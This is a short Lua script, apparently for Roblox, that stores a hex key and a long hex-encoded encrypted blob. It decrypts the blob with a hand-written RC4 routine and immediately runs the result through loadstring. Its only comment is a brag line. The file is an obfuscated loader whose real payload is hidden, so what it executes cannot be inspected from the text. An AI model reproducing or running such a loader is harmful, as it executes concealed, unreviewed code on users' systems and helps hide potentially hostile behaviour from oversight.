--[[ ⚓ El Capitan on top ]]
local k="2fd7f0b15a064a52f1bbb70e7bd165bb9197f2f09d7958885fa36d57886735c4"
local d="d259d56f6c1ef038019a4a07557c630f30e4ef2574ac26ae53c211a407dd5e1e78a21ddf8458babb36d19e2c254fd55afa96afd90e29b499a69c2c082e9810fc7b85bf73919fe33476db0521ffae1acc054059394cb45e9fcd671d0e8dcf910131fdfc17b011e12d8798c86b696b9ca946faaa0c5d5a198c11ce46f2fbd808437cb3c52862dba472a50f4eee746ef676949606bb7b875caa36306d04e6fa6157d537f63e04375e2c85eff0026758f11001cbf4250fd52b77c52392ce62e6b1e23d815c825bc97f518db757ddcb087c7bb31db4f9be2ca5e6b7a7c60ba731ac5f8217eee0e3f11f16f7c15c9963b5fe7db25815c8d1e4bc34db0f260b52453c03d68e3205d3e4ea32bb024967fa841e54cb94f78fe370955b42c3e5eb019546b51864942e328099c009179df862f2f12584fd48da1e74a7c87e2c918eea29bb4d3844d748a1385aa662caf4008c5876f2cb80a4d2"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
